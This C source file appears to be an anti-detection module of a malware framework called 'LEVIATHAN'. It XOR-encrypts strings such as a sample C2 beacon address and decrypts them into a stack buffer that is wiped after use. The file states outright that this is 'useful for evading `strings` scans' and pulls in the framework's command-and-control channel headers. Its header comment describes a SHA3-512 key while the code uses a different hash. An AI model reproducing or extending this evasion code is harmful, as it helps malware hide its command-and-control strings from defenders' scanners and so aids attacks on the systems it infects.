/*
 * LEVIATHAN — STRING ENCRYTION (OBFUSCATION)
 * Encrypts ASCII strings at rest, decrypts on demand into a stack
 * scratch buffer that's wiped when the caller returns. Default key is
 * a per-build SHA3-512 of (boot_time ^ __rdtsc()) — varies per build.
 *
 * Macro-style helper: lv_str(buf, "plaintext") yields the stack-decrypted
 * ASCII, zero-wiped at scope exit. Useful for evading `strings` scans.
 */

#include "../include/advanced.h"
#include "../c2_channels/c2_puremath.h"
#include <string.h>

#define LV_STR_MAX    256

typedef struct {
    u8  buf[LV_STR_MAX];
    u32 len;
} lv_str_ctx;

static void lv_str_decrypt(lv_str_ctx *ctx, const u8 *enc, u32 len, u8 key32[32]) {
    for (u32 i = 0; i < len && i < LV_STR_MAX - 1; i++) {
        ctx->buf[i] = enc[i] ^ key32[i % 32] ^ (u8)(i * 0x5D);
    }
    ctx->buf[len < LV_STR_MAX ? len : LV_STR_MAX - 1] = 0;
    ctx->len = len;
}

static void lv_str_wipe(lv_str_ctx *ctx) {
    SecureZeroMemory(ctx->buf, sizeof(ctx->buf));
    ctx->len = 0;
}

static void lv_str_make_key(u8 key32[32]) {
    u8 seed[16];
    u64 t = __rdtsc() ^ g_state.boot_time;
    memcpy(seed, &t, 8);
    memcpy(seed + 8, &g_state.node_id, 4);
    /* Pure math: cubic sponge hash (no SHA3) */
    pm_hash_256(seed, 12, key32);
}

/* Encrypt a buffer at build-time / builder-load time. */
static u32 lv_str_encrypt(const char *plain, u8 *out, u32 out_max, u8 key32[32]) {
    u32 n = 0;
    while (plain[n] && n < out_max) {
        out[n] = (u8)plain[n] ^ key32[n % 32] ^ (u8)(n * 0x5D);
        n++;
    }
    return n;
}

void ad_string_encrypt(void) {
    /* Demo runtime: pick a sample plaintext, encrypt -> decrypt -> verify. */
    u8 key32[32];
    lv_str_make_key(key32);

    static const char *sample = "LEVIATHAN://c2/omega/beacon";
    u8 enc[LV_STR_MAX];
    u32 len = lv_str_encrypt(sample, enc, sizeof(enc), key32);

    lv_str_ctx ctx;
    lv_str_decrypt(&ctx, enc, len, key32);
    if (memcmp(ctx.buf, sample, len) == 0) {
        g_state.mod_count = (g_state.mod_count + 1) & 0xFFFFFF;
    }
    lv_str_wipe(&ctx);
}
